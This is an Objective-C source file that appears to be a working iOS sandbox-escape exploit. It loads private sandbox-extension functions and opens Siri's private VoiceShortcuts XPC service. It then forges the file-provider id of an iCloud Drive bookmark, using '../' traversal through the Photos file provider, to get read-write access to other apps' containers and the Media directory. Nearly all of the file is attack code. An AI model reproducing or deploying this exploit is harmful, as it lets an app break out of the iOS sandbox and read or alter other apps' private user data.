#import "../Bridging.h"
#import "bs_bookmark.h"
#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <sys/stat.h>
#import <unistd.h>
#include <stdlib.h>
#include <string.h>

@class FPSandboxingURLWrapper;

@protocol BSVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper,
                                      NSData *unused,
                                      NSError *error))reply;
@end

static NSString *const kCarrier =
    @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
static NSString *const kMedia      = @"/private/var/mobile/Media";
static NSString *const kContainers = @"/private/var/mobile/Containers";

static NSMutableArray<NSString *> *gLog;
static NSXPCConnection *gConn;
static id<BSVoiceShortcuts> gProxy;

static void *gLib;
static int64_t (*p_consume)(const char *);
static char *(*p_issue)(const char *, const char *, uint32_t);
static int (*p_release)(int64_t);

#pragma mark - log

static void LOG(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    if (!gLog) gLog = [NSMutableArray array];
    @synchronized (gLog) {
        [gLog addObject:s];
        if (gLog.count > 500) [gLog removeObjectsInRange:NSMakeRange(0, gLog.count - 500)];
    }
    NSLog(@"(bs) %@", s);
}

NSArray<NSString *> *bs_log_lines(void) {
    if (!gLog) return @[];
    @synchronized (gLog) { return [gLog copy]; }
}

void bs_clear_log(void) {
    if (!gLog) return;
    @synchronized (gLog) { [gLog removeAllObjects]; }
}

static int FAIL(char **err, NSString *msg) {
    LOG(@"%@", msg);
    if (err) *err = strdup(msg.UTF8String);
    return -1;
}

#pragma mark - libsystem_sandbox

static BOOL bs_load(void) {
    static dispatch_once_t once;
    static BOOL ok;
    dispatch_once(&once, ^{
        gLib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        if (gLib) {
            p_consume = dlsym(gLib, "sandbox_extension_consume");
            p_issue   = dlsym(gLib, "sandbox_extension_issue_file");
            p_release = dlsym(gLib, "sandbox_extension_release");
        }
        ok = (p_consume != NULL && p_issue != NULL);
    });
    return ok;
}

int64_t bs_consume(const char *token) {
    if (!bs_load() || !token) return -1;
    return p_consume(token);
}

char *bs_issue(const char *path) {
    if (!bs_load() || !path) return NULL;
    return p_issue("com.apple.app-sandbox.read-write", path, 0);
}

int bs_release(int64_t handle) {
    if (!bs_load() || !p_release || handle < 0) return -1;
    return p_release(handle);
}

#pragma mark - VoiceShortcuts

// initWithMachServiceName:options: is API_UNAVAILABLE(ios) in the SDK but the
// class implements it at runtime, so go through performSelector.
static NSXPCConnection *bs_conn(NSString *name) {
    id conn = [NSXPCConnection alloc];
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    conn = [conn performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                      withObject:name
                      withObject:nil];
#pragma clang diagnostic pop
    return (NSXPCConnection *)conn;
}

static BOOL bs_connect(char **err) {
    if (gProxy) return YES;

    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);

    Protocol *proto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!proto) { FAIL(err, @"VCVoiceShortcutManagerXPCInterface unavailable"); return NO; }

    gConn = bs_conn(@"com.apple.siri.VoiceShortcuts.xpc");
    if (!gConn) { FAIL(err, @"cannot reach com.apple.siri.VoiceShortcuts.xpc"); return NO; }

    gConn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:proto];
    gConn.invalidationHandler = ^{ LOG(@"xpc invalidated"); };
    gConn.interruptionHandler = ^{ LOG(@"xpc interrupted"); };
    [gConn resume];

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        LOG(@"xpc error %@ (%ld)", e.domain, (long)e.code);
    }];

    LOG(@"connected to VoiceShortcuts");
    return YES;
}

static id bs_resolve(NSData *data, NSError **outErr, NSTimeInterval t) {
    __block id wrapper = nil;
    __block NSError *err = nil;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

    [gProxy resolveBookmarkData:data completion:^(FPSandboxingURLWrapper *w, NSData *u, NSError *e) {
        wrapper = w; err = e;
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(t * NSEC_PER_SEC)))) {
        if (outErr) *outErr = [NSError errorWithDomain:@"bs" code:1
                                              userInfo:@{NSLocalizedDescriptionKey: @"resolve timed out"}];
        return nil;
    }
    if (outErr) *outErr = err;
    return wrapper;
}

static int64_t consume_scope(id wrapper) {
    NSData *scope = nil;
    @try { scope = [wrapper valueForKey:@"scope"]; } @catch (__unused NSException *e) { return -1; }
    if (!scope.length) return -1;
    NSMutableData *token = [scope mutableCopy];
    uint8_t nul = 0;
    [token appendBytes:&nul length:1];
    return p_consume((const char *)token.bytes);
}

#pragma mark - carrier

static NSData *make_bookmark(NSString *path, uint64_t options, char **err) {
    NSError *e = nil;
    NSData *d = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:options
                                  includingResourceValuesForKeys:nil
                                                   relativeToURL:nil
                                                           error:&e];
    if (!d.length && err) *err = strdup((e.localizedDescription ?: @"bookmark failed").UTF8String);
    return d.length ? d : nil;
}

// Produces a resolved carrier bookmark plus the file-provider blob inside it.
static NSData *bs_carrier(NSString **blobOut, char **err) {
    // Bootstrap: consume a scope for the carrier's parent first.
    NSString *parent = [kCarrier stringByDeletingLastPathComponent];
    NSData *boot = make_bookmark(parent, 0, err);
    if (!boot) return nil;

    NSError *rerr = nil;
    id bw = bs_resolve(boot, &rerr, 8);
    if (!bw) { FAIL(err, [NSString stringWithFormat:@"bootstrap resolve: %@", rerr.localizedDescription]); return nil; }
    if (consume_scope(bw) < 0) LOG(@"bootstrap returned no scope (continuing)");

    NSData *carrier = nil;
    uint32_t off = UINT32_MAX;
    for (NSNumber *opt in @[@0, @(1UL << 26)]) {
        carrier = make_bookmark(kCarrier, opt.unsignedLongLongValue, err);
        if (!carrier) continue;
        off = bm_find_fpid(carrier.bytes, carrier.length);
        if (off != UINT32_MAX) break;
        carrier = nil;
    }
    if (!carrier) { FAIL(err, @"carrier bookmark has no fpid"); return nil; }

    size_t len = carrier.length;
    uint32_t header; memcpy(&header, carrier.bytes + 12, 4);
    size_t base = (size_t)header + off;
    if (base + 8 > len) { FAIL(err, @"fpid record truncated"); return nil; }

    uint32_t slen; memcpy(&slen, carrier.bytes + base, 4);
    if (base + 8 + slen > len) { FAIL(err, @"fpid record invalid"); return nil; }

    NSString *ident = [[NSString alloc] initWithBytes:carrier.bytes + base + 8
                                               length:slen
                                             encoding:NSUTF8StringEncoding];
    NSArray *parts = [ident componentsSeparatedByString:@"/"];
    if (parts.count < 4) { FAIL(err, [NSString stringWithFormat:@"unexpected fpid %@", ident]); return nil; }

    if (blobOut) *blobOut = parts[1];
    LOG(@"carrier ready (%lu bytes, blob %lu chars)", (unsigned long)len, (unsigned long)[parts[1] length]);
    return carrier;
}

#pragma mark - grant

int bs_grant(const char *target_cstr, char **error) {
    if (!bs_load()) { FAIL(error, @"libsystem_sandbox unavailable"); return -1; }
    if (!bs_connect(error)) return -1;

    NSString *target = target_cstr
        ? [[NSString stringWithUTF8String:target_cstr] stringByStandardizingPath]
        : @"/private/var/mobile/Containers/Data/Application";

    if (![target isEqualToString:kMedia] && ![target hasPrefix:[kMedia stringByAppendingString:@"/"]] &&
        ![target isEqualToString:kContainers] && ![target hasPrefix:[kContainers stringByAppendingString:@"/"]]) {
        return FAIL(error, @"target outside Media/Containers");
    }

    int before = access(target.fileSystemRepresentation, R_OK);
    LOG(@"target %@ (readable=%@)", target, before == 0 ? @"yes" : @"no");

    NSString *blob = nil;
    NSData *carrier = bs_carrier(&blob, error);
    if (!carrier) return -1;

    // Resolve the carrier once to learn the real provider root, then walk the
    // "../" depth until the provider lands exactly on the target.
    NSError *rerr = nil;
    id cw = bs_resolve(carrier, &rerr, 8);
    NSString *rootPath = nil;
    @try { rootPath = [[cw valueForKey:@"url"] path]; } @catch (__unused NSException *e) {}
    if (cw) consume_scope(cw);

    NSUInteger base = MAX((NSInteger)1, (NSInteger)rootPath.pathComponents.count - 1);
    LOG(@"provider root %@ (depth %lu)", rootPath ?: @"unknown", (unsigned long)base);

    for (NSInteger d = (NSInteger)base - 1; d <= (NSInteger)base + 1; d++) {
        if (d < 1) continue;

        NSMutableString *rel = [NSMutableString string];
        for (NSInteger i = 0; i < d; i++) [rel appendString:@"../"];
        [rel appendString:[target substringFromIndex:1]];

        NSString *fpid = [NSString stringWithFormat:
            @"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, rel];

        uint8_t *forged_bytes = NULL; size_t forged_len = 0;
        if (!bm_replace_fpid(carrier.bytes, carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
            return FAIL(error, @"fpid forge failed");
        }
        NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
        free(forged_bytes);

        NSError *e = nil;
        id w = bs_resolve(forged, &e, 8);
        if (!w) { LOG(@"depth %ld: %@", (long)d, e.localizedDescription ?: @"no wrapper"); continue; }

        NSString *resolved = nil;
        @try { resolved = [[w valueForKey:@"url"] path]; } @catch (__unused NSException *x) {}
        LOG(@"depth %ld -> %@", (long)d, resolved ?: @"(nil)");

        if (!resolved || ![resolved.stringByStandardizingPath isEqualToString:target]) continue;

        int64_t handle = consume_scope(w);
        if (handle < 0) { LOG(@"depth %ld: no scope in reply", (long)d); continue; }

        int after = access(target.fileSystemRepresentation, R_OK | W_OK);
        LOG(@"consumed handle %lld, writable=%@", handle, after == 0 ? @"yes" : @"no");
        if (after == 0) return 0;
    }

    return FAIL(error, @"no depth resolved to the target");
}
